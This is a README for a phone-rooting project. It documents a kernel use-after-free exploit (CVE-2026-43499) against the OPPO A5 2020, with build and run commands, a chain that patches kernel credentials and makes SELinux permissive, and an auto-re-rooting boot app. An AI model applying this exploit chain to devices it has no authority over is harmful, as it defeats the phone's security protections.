# OPPO A5 (2020) root — CPH1943 / C.98

Root for the OPPO A5 2020 (CPH1943, Android 10, ColorOS 7.1, build CPH1943EX_11_C.98, kernel 4.14.117)
using the GhostLock futex-PI use-after-free issue (CVE-2026-43499), with Magisk 31.1 providing `su`.

Tested on CPH1943 / C.98. The other models in the family (CPH1931 / CPH1933 / CPH1935 / CPH1959)
run the same kernel tree but different builds — expect to re-derive the kernel offsets in
`exploit/targets/oppo-cph1931/target.h` for them.

## Status

```
$ adb shell 'magisk64 -v'
31.1:MAGISK:R
$ adb shell 'su -c id'
uid=0(root) gid=0(root) groups=0(root),... context=u:r:oppo_shell:s0
```

- Root is re-applied after every reboot (nothing persistent is written to the system itself).
- Bootloader: still **locked** (`ro.boot.verifiedbootstate=green`, `ro.boot.flash.locked=1`).
  Root works without an unlock; unlock findings and next steps: [docs/unlock-status.md](docs/unlock-status.md).
- Device-side: `bootapp/` (package `dev.ghostroot.boot`) re-roots the phone by itself after a
  reboot — ~1.5 min after boot, no PC attached. It talks to the phone's own adbd on
  127.0.0.1:5555 and runs the exploit in `shell` context. See
  [docs/persistence.md](docs/persistence.md).
- Host-side fallback: `scripts/41-auto-root.sh` re-roots over USB after each reboot.

## Requirements

| Item | Tested with |
|---|---|
| Device | CPH1943, CPH1943EX_11_C.98, Android 10 / ColorOS 7.1, kernel 4.14.117-perf+ |
| NDK | r27c (r29 works as well) |
| Magisk | v31.1 APK |
| Host | Linux with adb, unzip |

USB debugging must be enabled and the device authorized in adb.

## Build

```bash
cd exploit
make NDK=/path/to/android-ndk-r27c
# -> preload.so, build/embed/su_daemon_aarch64_pie
```

## Run

```bash
export ANDROID_SERIAL=<your device serial>   # optional if exactly one device is attached
./scripts/40-root-magisk.sh /path/to/Magisk-v31.1.apk
```

The script pushes `preload.so` and the Magisk arm64 binaries to `/data/local/tmp`, starts the
exploit, waits for `cfi wr: DONE`, then checks `magisk64 -v` and `su -c id`.

Run it manually (see [docs/root-guide.md](docs/root-guide.md) for the details):

```bash
PID=$(adb shell pidof adbd | tr -d '\r')
adb shell "cd /data/local/tmp && env LD_PRELOAD=./preload_cph1943.so \
  KCFI_UNLOCK_CHAIN=early KCFI_MAX_ATTEMPTS=1 KCFI_FOPS_RW=file KCFI_WRITE_ROOT=1 \
  KCFI_HOLD=1 KCFI_G29=1 KCFI_SID_PID=$PID id > g.log 2>&1"
```

**One punch per boot.** If a run fails, reboot the phone and try again.

## What it does

1. KGSL leak → kernel base (KASLR) and a fake page in kernel memory.
2. GhostLock (futex PI UAF) → overwrite the pselect fd_set backing store → configfs fake fops
   → arbitrary kernel read.
3. `KCFI_WRITE_ROOT=1` → arbitrary kernel write through the configfs store path → patch
   `cred` (securebits, caps) and switch uid/gid with the whitelisted `setresuid`/`setresgid` →
   uid 0.
4. `policydb.permissive_map` forgery → every SELinux type becomes permissive.
5. Switch the exploit thread to the init domain, setns into adbd's mount namespace, bind-mount
   `/data/local/tmp/sbsu` over `/sbin`, start `/sbin/magisk64 --daemon` in the init domain.
6. Insert the su policy row for uid 2000 (adb shell) and create `/sbin/su` as a symlink to
   `magisk64`.
7. Restore the ashmem miscdevice fops it replaced.

Background and the pitfalls found on the way are in [docs/technical-notes.md](docs/technical-notes.md).

## Repository layout

```
exploit/        the exploit (GhostLock port for C.98) + build files
bootapp/        device-side boot app: re-roots itself via local adbd (no PC)
scripts/40-root-magisk.sh   build-and-run root + Magisk bootstrap
scripts/41-auto-root.sh     host watchdog: re-root after reboot (systemd --user unit)
docs/root-guide.md          step-by-step root/Magisk guide
docs/persistence.md         re-root watchdog, and why device-side booting does not work
docs/technical-notes.md     exploit chain, OPPO root check, offsets and gotchas
docs/device.md              tested device profile
```

## Notes and limitations

- State (permissive map, magiskd, `/sbin` bind mount) does not survive a reboot. Re-run the
  script after boot, or use the watchdog.
- Magisk is used as a binary payload only: no Magisk-patched boot image, no modules, Zygisk is
  not set up. `su` works for uid 2000 (adb shell).
- The exploit reuses the OPPO `oppo_root_check` quirk: it panics the device when a process
  without seccomp changes uid during a syscall that is not a set*id call. Shell context has no
  seccomp filter, so the stock adb shell works. Do not change uid outside the whitelisted
  calls while the exploit runs.
- Earlier persistent-map experiments went wrong when the permissive ebitmap nodes overlapped the
  exploit's working page (0xd00..0xf80). Nodes are placed at 0xb00.

## Credits

- GhostLock / CVE-2026-43499 research and PoC: [GhostLock-OPPO-PCKM00](https://github.com/yijiacloud/GhostLock-OPPO-PCKM00) (Apache-2.0)
- Reference work: [WJNKAC/CVE-2026-43499-OPPO-A5-PBBT30](https://github.com/WJNKAC/CVE-2026-43499-OPPO-A5-PBBT30)
- Magisk: [topjohnwu/Magisk](https://github.com/topjohnwu/Magisk) (GPL-3.0)

## License

MIT for this repository. `exploit/` contains code derived from GhostLock-OPPO-PCKM00 under
Apache-2.0 — see `exploit/LICENSE-APACHE-2.0` and `exploit/NOTICE`.
